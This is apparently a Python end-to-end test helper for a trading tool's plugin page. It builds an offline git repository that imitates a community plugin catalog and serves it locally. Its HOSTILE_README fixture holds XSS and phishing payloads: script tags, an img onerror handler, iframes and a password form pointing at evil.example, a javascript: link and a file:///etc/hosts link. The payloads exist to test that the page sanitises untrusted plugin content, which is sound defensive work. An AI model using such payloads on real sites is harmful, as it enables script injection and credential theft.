"""The plugin catalog of the Plugins e2e specs: a git repository on disk that stands for the
community repository, read with no network.

``python web/e2e/plugin_catalog.py <work> serve <port> [<serve options>...]`` builds the repository
once under ``<work>`` and runs ``vth serve`` on 127.0.0.1 (with the options given, such as
``--allow-host``) with the source list replaced by that repository:
the catalog and its files are read from the working tree, and the folders are staged with git
over ``file://``. ``python web/e2e/plugin_catalog.py <work> cli <args...>`` runs one ``vth``
command against the same repository, as if a person typed it on this terminal, so a spec can run
the command line the page shows.

``python web/e2e/plugin_catalog.py <work> serve-paired <port>`` runs the same server as one that
can pair the page (PLG-45): it stands in the foreground of its terminal, and that terminal is the
file ``<work>/terminal.txt``, where the spec reads the code as a person reads their screen. It runs
in a throwaway environment ``<work>/venv`` that sees this repository's packages, so the package a
spec installs by click goes there and never into the repository's own. The dataset's download job
is the one thing that does not run: it would reach the vendor.

The repository holds an official and a community page plugin of several versions (one withdrawn,
one that asks for more), a Python package (its source, which pip builds), a built-in and a community
profile and a dataset, and ``releases.json`` with the time of some of the versions. The description
of the official plugin holds ``<script>``: the page must show it as text.

With ``VTH_E2E_CATALOG=v2`` the same entries are written as catalog index version 2
(``vth.plugin.catalog.v2``): every entry under ``<kind>/<owner>/<name>/``, every version in its own
folder, the package line with ``package`` and a commit per version. The listing the page reads is
the same for both. Its entries describe themselves in a ``README.md``: that of the package belongs
to the commit its catalog line names, and names a picture the catalog does not list; that of the
official page plugin places its first screenshot; that of the community page plugin is hostile.

With ``VTH_E2E_RELEASES=1`` (version 1 only) the package has a second release, 1.1.0, to update to
and roll back from, and the catalog also lists ``kimnt93/old-split``, a package whose only version
its author withdrew. Without it the listing stays as the other specs count it.
"""

from __future__ import annotations

import hashlib
import json
import os
import re
import struct
import subprocess
import sys
import sysconfig
import time
import zlib
from pathlib import Path
from typing import Any

REPO = "https://github.com/test/community"
#: The catalog index version the repository is written in: 1 (the default) or 2.
V2 = os.environ.get("VTH_E2E_CATALOG") == "v2"
#: One more release of the package, and a package whose only version is withdrawn.
RELEASES = os.environ.get("VTH_E2E_RELEASES") == "1" and not V2
#: Where an entry of each kind lives, ``{owner}`` and ``{name}`` filled in.
BASE = {
    "js": "page/{owner}/{name}" if V2 else "plugins/{owner}/{name}",
    "profile": "profile/{owner}/{name}" if V2 else "profiles/{owner}/{name}",
    "dataset": "dataset/{owner}/{name}" if V2 else "datasets/{owner}/{name}",
}
TWAP_DIR = "execution/kimnt93/twap/1.0.0" if V2 else "execution/kimnt93.twap"
STAMP = "2026-12-14T09:30:00Z"
#: ``releases.json``: when each version came out. The package and the dataset have no time.
RELEASED = {
    "schema": "vth.plugin.releases.v1",
    "released": {
        "equitysi/yahoo-chart": {
            "1.0.0": "2026-11-02T08:00:00Z",
            "1.1.0": "2026-12-10T08:00:00Z",
        },
        "kimnt93/dnse-data": {"1.0.0": "2026-10-05T08:00:00Z", "1.2.0": "2026-12-28T08:00:00Z"},
        "kimnt93/tight-spot": {"1.0.0": "2026-12-20T08:00:00Z"},
    },
}
DESCRIPTION = (
    "Candles of any Yahoo symbol, read through the host.\n"
    '<script>alert("not run")</script> <b>not bold</b>\n'
)
CHANGELOG = "1.1.0: a stream of live bars.\n1.0.0: the first release.\n"
#: What stands in each README of version 2 after its front matter.
YAHOO_README = """\
# Yahoo chart

Candles of **any Yahoo symbol**, read through the host.

![The chart of one symbol](assets/shot-1.png)

## Use it

1. Open the panel.
2. Type a symbol, such as `AAPL`.
"""
TWAP_README = """\
# TWAP orders

Splits one order into child orders of the *same size*, spread evenly over time.

![Ten child orders over one hour](./assets/schedule.png)

## When to use it

| Order | Use it |
| :-- | :-- |
| Large, no hurry | yes |
| Small | no |

- It needs a start and an end.
- It never trades after the end.
"""
HOSTILE_README = """\
# DNSE data

Words before.

<script>alert("script")</script>
<img src="https://evil.example/pixel.png" onerror="alert('img')">
<iframe src="https://evil.example/"></iframe>
<style>body { display: none }</style>
<form action="https://evil.example/"><input name="password"></form>

![Tracker](https://evil.example/pixel.png) ![Drawing](assets/x.svg)
![Up](../../other/assets/cover.png)

[Run it](javascript:alert(1)) and [read a file](file:///etc/hosts), then
[https://good.example/login](https://evil.example/login).

Words after.
"""
SENDS = "The symbols you chart, to the stream."
PYPROJECT = """[build-system]
requires = ["setuptools>=77"]
build-backend = "setuptools.build_meta"

[project]
name = "kimnt93.twap"
version = "1.0.0"

[project.entry-points."vector_trading.execution"]
kimnt93-twap = "vth.community_kimnt93.twap:Twap"

[tool.setuptools.packages.find]
where = ["src"]

[tool.vth]
kind = "execution"
contract_revision = 1
"""
PROFILE = (
    "market_id: tight_spot\nkind: spot\ncurrency: USDT\ntimezone: UTC\n"
    'trading_sessions: ["00:00-24:00"]\ntrading_days_per_year: 365\n'
    "allow_short: false\nlot_size: 0.00001\ntaker_fee_bps: 2.0\n"
)
TWAP = """\
from collections.abc import Mapping
from typing import Any

from vector_trading.services.execution import EXEC_CONTRACT_REVISION, Finish


class Twap:
    name = "kimnt93-twap"
    version = "1.0.0"
    options_schema: Mapping[str, str] = {}
    contract_revision = EXEC_CONTRACT_REVISION
    plan_with_history = None

    def validate(self, parent: Any, constraints: Any) -> None:
        del parent, constraints

    def plan(self, parent: Any, constraints: Any) -> tuple[Any, ...]:
        return ()

    def decide(self, snapshot: Any, state: Any) -> Any:
        return Finish("done")


VERSION = "1.0.0"
"""
RECIPE = {
    "schema": "vth.dataset.v1",
    "requests": [
        {
            "source": "dnse",
            "market": "hose",
            "interval": "1d",
            "group": "VN30",
            "start": "2015-01-01",
        },
        {
            "source": "dnse",
            "market": "hose",
            "interval": "1d",
            "symbols": ["AAA", "BBB"],
            "start": "2016-01-01",
        },
        {
            "source": "dnse",
            "market": "hose",
            "interval": "1d",
            "symbols": ["CCC"],
            "start": "2018-01-01",
        },
    ],
    "hosts": ["https://vendor.example"],
    "sends": "The symbols, the interval and the date range.",
}


def _png(width: int, height: int, rgb: tuple[int, int, int]) -> bytes:
    """A plain PNG of one colour with a lighter band, so a screenshot shows the picture."""
    rows = []
    for y in range(height):
        shade = tuple(min(255, c + 60) for c in rgb) if height // 3 < y < height // 2 else rgb
        rows.append(b"\x00" + bytes(shade) * width)
    raw = zlib.compress(b"".join(rows), 9)

    def chunk(kind: bytes, data: bytes) -> bytes:
        crc = zlib.crc32(kind + data) & 0xFFFFFFFF
        return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", crc)

    header = struct.pack(">IIBBBBB", width, height, 8, 2, 0, 0, 0)
    return b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", header) + chunk(b"IDAT", raw) + chunk(b"IEND", b"")


def _asset(path: str, data: bytes, **over: str) -> dict[str, object]:
    return {"path": path, "sha256": hashlib.sha256(data).hexdigest(), "bytes": len(data), **over}


def _manifest(
    name: str, title: str, version: str, permissions: list[str], connect: list[str]
) -> str:
    return json.dumps(
        {
            "schema": "vth.plugin.v1", "name": name, "title": title, "version": version,
            "entry": "index.html", "icon": "chart", "host_api": 1, "permissions": permissions,
            "connect": connect, "sends": SENDS,
        }
    )  # fmt: skip


def _readme(kind: str, title: str, summary: str, notes: dict[str, str], body: str) -> str:
    """A ``README.md``: the front matter of the entry, and ``body``."""
    front = [
        ("kind", kind), ("title", title), ("summary", summary), ("license", "MIT"),
        ("changelog", notes),
    ]  # fmt: skip
    return "\n".join(["---", *(f"{k}: {json.dumps(v)}" for k, v in front), "---", "", body])


def _js(
    files: dict[str, str | bytes],
    owner: str,
    name: str,
    title: str,
    versions: dict[str, tuple[bool, list[str], list[str]]],
    latest: str,
    summary: str,
    colour: tuple[int, int, int],
) -> dict[str, object]:
    base = BASE["js"].format(owner=owner, name=name)
    for version, (_yanked, permissions, connect) in versions.items():
        files[f"{base}/{version}/vth-plugin.json"] = _manifest(
            name, title, version, permissions, connect
        )
        files[f"{base}/{version}/index.html"] = f"<!doctype html><p>{title} {version}</p>\n"
    if V2:
        notes = dict(line.split(": ", 1) for line in CHANGELOG.splitlines())
        body = YAHOO_README if owner == "equitysi" else HOSTILE_README
        files[f"{base}/README.md"] = _readme("page", title, summary, notes, body)
    else:
        files[f"{base}/DESCRIPTION.txt"] = DESCRIPTION if owner == "equitysi" else f"{summary}\n"
        files[f"{base}/CHANGELOG.md"] = CHANGELOG
    _yanked, permissions, connect = versions[latest]
    return {
        "owner": owner, "name": name, "title": title, "kind": "page" if V2 else "js",
        "latest": latest,
        "versions": [
            {"version": v, "folder": f"{base}/{v}", "yanked": y}
            for v, (y, _p, _c) in versions.items()
        ],
        **_entry(files, base, title, summary, colour),
        # The advisory copies of the latest manifest, as the community index carries them.
        "hosts": connect, "permissions": permissions,
    }  # fmt: skip


def _entry(
    files: dict[str, str | bytes], base: str, title: str, summary: str, colour: tuple[int, int, int]
) -> dict[str, object]:
    """The entry fields of a line (they come together): a cover and two screenshots in PNG."""
    cover = _png(320, 180, colour)
    shots = [
        _png(640, 360, colour),
        _png(640, 360, (colour[0] // 2, colour[1] // 2, colour[2] // 2)),
    ]
    files[f"{base}/assets/cover.png"] = cover
    for n, shot in enumerate(shots, 1):
        files[f"{base}/assets/shot-{n}.png"] = shot
    owner = base.split("/")[1].split(".")[0]  # both layouts put the owner second
    return {
        "summary": summary, "tags": ["community"], "license": "MIT",
        "support_url": f"https://github.com/{owner}/vth-plugins/issues",
        "cover": _asset(f"{base}/assets/cover.png", cover),
        "screenshots": [
            _asset(f"{base}/assets/shot-{n}.png", shot, alt=f"Screen {n} of {title}")
            for n, shot in enumerate(shots, 1)
        ],
    }  # fmt: skip


def _git(cwd: Path, *args: str) -> str:
    done = subprocess.run(  # noqa: S603
        ["git", *args],  # noqa: S607
        cwd=cwd, capture_output=True, text=True, check=False,
        stdin=subprocess.DEVNULL, timeout=60,
    )  # fmt: skip
    if done.returncode != 0:
        raise SystemExit(f"git {' '.join(args)}: {done.stderr}")
    return done.stdout.strip()


def _home(work: Path) -> None:
    """A throwaway HOME whose git takes ``file://`` repositories; no system git config."""
    home = work / "githome"
    home.mkdir(parents=True, exist_ok=True)
    for key in list(os.environ):
        if key.startswith(("GIT_", "VT_")):
            del os.environ[key]
    os.environ["HOME"] = str(home)
    os.environ["XDG_CONFIG_HOME"] = str(home / ".config")
    os.environ["GIT_CONFIG_NOSYSTEM"] = "1"
    os.environ["VT_PLUGINS_JS_DIR"] = str(work / "plugins-js")
    for key, value in (
        ("user.email", "e2e@example.test"), ("user.name", "e2e"),
        ("init.defaultBranch", "main"), ("protocol.file.allow", "always"),
    ):  # fmt: skip
        _git(home, "config", "--global", key, value)


def build(work: Path) -> Path:
    """The repository under ``work/community``, built once."""
    repo = work / "community"
    if (repo / ".git").is_dir():
        return repo
    files: dict[str, str | bytes] = {}
    lines = [
        _js(
            files, "equitysi", "yahoo-chart", "Yahoo chart",
            {"1.0.0": (False, ["market.read"], ["wss://stream.example.com"]),
             "1.1.0": (False, ["market.read"], ["wss://stream.example.com"])},
            "1.1.0", "Candles of any Yahoo symbol.", (37, 99, 235),
        ),
        _js(
            files, "kimnt93", "dnse-data", "DNSE data",
            {"1.0.0": (True, ["market.read"], []),
             "1.1.0": (False, ["market.read"], []),
             "1.2.0": (False, ["market.read"], ["https://api.dnse.com.vn"])},
            "1.2.0", "OHLCV explorer for DNSE datasets.", (22, 163, 74),
        ),
    ]  # fmt: skip
    tight, vn30 = (BASE[kind].format(owner="kimnt93", name=n) for kind, n in
                   (("profile", "tight-spot"), ("dataset", "vn30")))  # fmt: skip
    files[f"{TWAP_DIR}/pyproject.toml"] = PYPROJECT
    files[f"{TWAP_DIR}/src/vth/community_kimnt93/twap/__init__.py"] = TWAP
    files[f"{tight}/1.0.0/profile.yaml"] = PROFILE
    files[f"{vn30}/1.0.0/dataset.json"] = json.dumps(RECIPE, indent=1)
    twap_base = "execution/kimnt93/twap" if V2 else TWAP_DIR
    spread = "Child orders spread evenly over time."
    twap: dict[str, object] = {
        "owner": "kimnt93", "title": "TWAP orders", "kind": "execution", "latest": "1.0.0",
        **_entry(files, twap_base, "TWAP orders", spread, (217, 119, 6)),
    }  # fmt: skip
    if V2:
        files[f"{twap_base}/assets/schedule.png"] = _png(800, 300, (13, 148, 136))
        files[f"{twap_base}/README.md"] = _readme(
            "execution", "TWAP orders", spread, {"1.0.0": "the first release."}, TWAP_README
        )
    repo.mkdir(parents=True)
    _git(repo, "init", "-q")
    _write(repo, files)
    first = _commit(repo, "the entries")
    if V2:
        twap |= {
            "name": "twap", "package": "kimnt93.twap",
            "versions": [{"version": "1.0.0", "folder": TWAP_DIR, "commit": first}],
        }  # fmt: skip
    else:
        twap |= {
            "slug": "twap", "name": "kimnt93.twap", "folder": TWAP_DIR,
            "versions": [{"version": "1.0.0", "commit": first}],
        }  # fmt: skip
    if RELEASES:
        lines.append(_more_releases(repo, files, twap))
    lines += [
        twap,
        {
            "owner": "equitysi", "name": "binance-spot", "title": "Binance spot",
            "kind": "profile", "latest": "1.0.0",
            "versions": [{"version": "1.0.0", "built_in": "binance_spot"}],
        },
        {
            "owner": "kimnt93", "name": "tight-spot", "title": "Tight spot", "kind": "profile",
            "latest": "1.0.0",
            "versions": [{"version": "1.0.0", "folder": f"{tight}/1.0.0"}],
            **_entry(
                files, tight, "Tight spot",
                "A spot market with a 2 bps taker fee.", (147, 51, 234),
            ),
        },
        {
            "owner": "kimnt93", "name": "vn30", "title": "VN30 daily", "kind": "dataset",
            "latest": "1.0.0",
            "versions": [{"version": "1.0.0", "folder": f"{vn30}/1.0.0"}],
            **_entry(
                files, vn30, "VN30 daily",
                "Daily bars of the VN30 basket.", (220, 38, 38),
            ),
            "hosts": ["https://vendor.example"],
        },
    ]  # fmt: skip
    if V2:
        index = {
            "schema": "vth.plugin.catalog.v2", "revision": 1, "generated_at": STAMP,
            "entries": lines,
        }  # fmt: skip
    else:
        index = {
            "schema": "vth.plugin.catalog.v1", "revision": 1, "generated_at": STAMP,
            "plugins": lines,
        }  # fmt: skip
    texts = {"index.json": json.dumps(index, indent=1), "releases.json": json.dumps(RELEASED)}
    _write(repo, {**files, **texts})
    _commit(repo, "the catalog")
    _git(repo, "config", "uploadpack.allowFilter", "true")
    _git(repo, "config", "uploadpack.allowAnySHA1InWant", "true")
    return repo


def _more_releases(
    repo: Path, files: dict[str, str | bytes], twap: dict[str, Any]
) -> dict[str, object]:
    """Release 1.1.0 of the package ``twap``, and give the line of ``kimnt93/old-split``, the same
    code under another name, whose only version is withdrawn."""
    old = "execution/kimnt93.old-split"
    module = "src/vth/community_kimnt93/{}/__init__.py"
    for path, text in (("pyproject.toml", PYPROJECT), (module.format("twap"), TWAP)):
        files[f"{TWAP_DIR}/{path}"] = text.replace("1.0.0", "1.1.0")
    files[f"{old}/pyproject.toml"] = (
        PYPROJECT.replace('name = "kimnt93.twap"', 'name = "kimnt93.old-split"')
        .replace("kimnt93-twap", "kimnt93-old-split")
        .replace("community_kimnt93.twap:", "community_kimnt93.old_split:")
    )
    files[f"{old}/{module.format('old_split')}"] = TWAP.replace("kimnt93-twap", "kimnt93-old-split")
    _write(repo, files)
    commit = _commit(repo, "more releases")
    twap["latest"] = "1.1.0"
    twap["versions"].append({"version": "1.1.0", "commit": commit})
    summary = "Two child orders, replaced by TWAP orders."
    return {
        "owner": "kimnt93", "slug": "old-split", "name": "kimnt93.old-split", "folder": old,
        "title": "Old split orders", "kind": "execution", "latest": "1.0.0",
        "versions": [{"version": "1.0.0", "commit": commit, "yanked": True}],
        **_entry(files, old, "Old split orders", summary, (100, 116, 139)),
    }  # fmt: skip


def _write(repo: Path, files: dict[str, str | bytes]) -> None:
    for name, data in files.items():
        path = repo / name
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(data, bytes):
            path.write_bytes(data)
        else:
            path.write_text(data, encoding="utf-8")


def _commit(repo: Path, message: str) -> str:
    _git(repo, "add", "-A")
    _git(repo, "commit", "-q", "-m", message)
    return _git(repo, "rev-parse", "HEAD")


def _show(repo: Path, what: str) -> bytes | None:
    """The bytes of ``<commit>:<path>``, or None when that commit has no such file."""
    done = subprocess.run(  # noqa: S603
        ["git", "show", what],  # noqa: S607
        cwd=repo, capture_output=True, check=False, stdin=subprocess.DEVNULL, timeout=60,
    )  # fmt: skip
    return done.stdout if done.returncode == 0 else None


def _source() -> None:
    """A made-up source under the id the dataset of the repository asks for, as if its plugin were
    installed. Nothing here downloads from it."""
    from vector_trading.services.sources import SOURCES
    from vector_trading.services.sources.base import Chunk, DownloadRequest, Market, Source

    class Vendor(Source):
        id = "dnse"
        name = "DNSE"
        description = "A made-up market for the browser tests."
        hosts = ("vendor.example",)
        markets = (
            Market("hose", "HOSE", "stock", "VND", "Asia/Ho_Chi_Minh", ("1m", "1d"), close="14:45"),
        )

        def plan(self, request: DownloadRequest) -> list[Chunk]:
            return [Chunk(symbol, request.start, request.end) for symbol in request.symbols]

    len(SOURCES)  # read the installed ones first
    SOURCES["dnse"] = Vendor  # type: ignore[index]


def _use(work: Path, repo: Path) -> None:
    """Replace the shipped source list with the repository: its files are read from the working
    tree, or with a commit from ``git show``, never from the network, and git stages its folders
    over ``file://``."""
    from vector_trading.services import plugin_manager
    from vector_trading.services.plugin_sources import registry
    from vector_trading.services.plugin_sources.raw_http import Reply
    from vector_trading.services.plugin_sources.raw_source import RawSource

    class Local:
        def get(self, path: str, *, etag: str | None, limit: int, timeout: float = 10.0) -> Reply:
            parts = path.split("/", 4)
            if len(parts) != 5:
                return Reply(404, None, b"")
            at, name = parts[3:]
            if re.fullmatch("[0-9a-f]{40}", at):
                body = _show(repo, f"{at}:{name}")
            else:
                body = (repo / name).read_bytes() if (repo / name).is_file() else None
            if body is None:
                return Reply(404, None, b"")
            tag = f'"{hashlib.sha256(body).hexdigest()[:16]}"'
            if etag == tag:
                return Reply(304, tag, b"")
            return Reply(200, tag, body[: limit + 1])

    origin = RawSource("github", REPO, cache=work / "cache", http=Local(), stage_url=repo.as_uri())
    registry.sources = lambda: (origin,)  # type: ignore[assignment]
    plugin_manager.GIT_PROTOCOL = "file"
    _source()


def _venv(work: Path) -> Path:
    """``<work>/venv``: a Python environment of its own that sees this one's packages (a ``.pth``
    file adds them), so pip installs and removes there."""
    python = work / "venv" / "bin" / "python3"
    if not python.exists():
        subprocess.run(  # noqa: S603
            [sys.executable, "-m", "venv", "--without-pip", str(work / "venv")],
            check=True, stdin=subprocess.DEVNULL, timeout=120,
        )  # fmt: skip
        ask = "import sysconfig; print(sysconfig.get_paths()['purelib'])"
        done = subprocess.run(  # noqa: S603
            [str(python), "-c", ask], capture_output=True, text=True, check=True, timeout=60
        )
        parent = sysconfig.get_paths()["purelib"]
        line = f"import site; site.addsitedir({parent!r})\n"
        (Path(done.stdout.strip()) / "_vth_e2e_parent.pth").write_text(line, encoding="utf-8")
    return python


def _pairable(work: Path) -> None:
    """The server leads its terminal, and its terminal is ``<work>/terminal.txt``."""
    from functools import partial

    from vector_trading.services import plugin_changes, plugin_datasets
    from vector_trading.services.plugin_ui_session import UiSessions

    screen = work / "terminal.txt"

    def tell(text: str) -> bool:
        with screen.open("a", encoding="utf-8") as out:
            out.write(text)
        return True

    plugin_changes.UiSessions = partial(UiSessions, present=lambda: True, tell=tell)  # type: ignore[misc]

    class Offline:
        """The download job of a dataset, which would reach the vendor: it fetches no bar. It says
        what the real one says, a request a symbol, each long enough for the page to read it; the
        last symbol has no data."""

        @staticmethod
        def run_download(_settings: Any, body: Any, *, progress: Any, **_kw: Any) -> dict[str, Any]:
            names = [name for leg in body["legs"] for name in leg["symbols"]]
            for done, name in enumerate(names):
                said = {"chunks_done": done, "chunks_total": len(names), "rows": 12_050 * done}
                progress(95.0 * done / len(names), name, {**said, "symbol": name})
                time.sleep(1.5)
            *kept, last = names
            return {"rows": 12_050 * len(kept), "symbols": kept, "skipped": [last]}

    plugin_datasets.downloads = Offline  # type: ignore[assignment]
    plugin_datasets._symbols = lambda request, _http: list(request.symbols) or [request.group]


def main() -> None:
    work = Path(sys.argv[1]).resolve()
    mode, rest = sys.argv[2], sys.argv[3:]
    work.mkdir(parents=True, exist_ok=True)
    if mode == "serve-paired":
        python = _venv(work)
        os.execv(python, [str(python), __file__, str(work), "paired", *rest])  # noqa: S606
    _home(work)
    repo = build(work)
    _use(work, repo)
    from vector_trading.cli import main as cli
    from vector_trading.cli import runner

    if mode in ("serve", "paired"):
        if mode == "paired":
            _pairable(work)
        home = ["--home", str(work / "home")]
        args = ["serve", "--host", "127.0.0.1", "--port", rest[0], *home, *rest[1:]]
    elif mode == "cli":
        # The spec stands for the person at the terminal: the typed name is in argv already.
        runner._leads_terminal = lambda: True  # type: ignore[assignment]
        args = [*rest, "--home", str(work / "home")]
    else:
        raise SystemExit(f"unknown mode {mode!r}: serve or cli")
    sys.argv = ["vth", *args]
    cli.main()


if __name__ == "__main__":
    main()
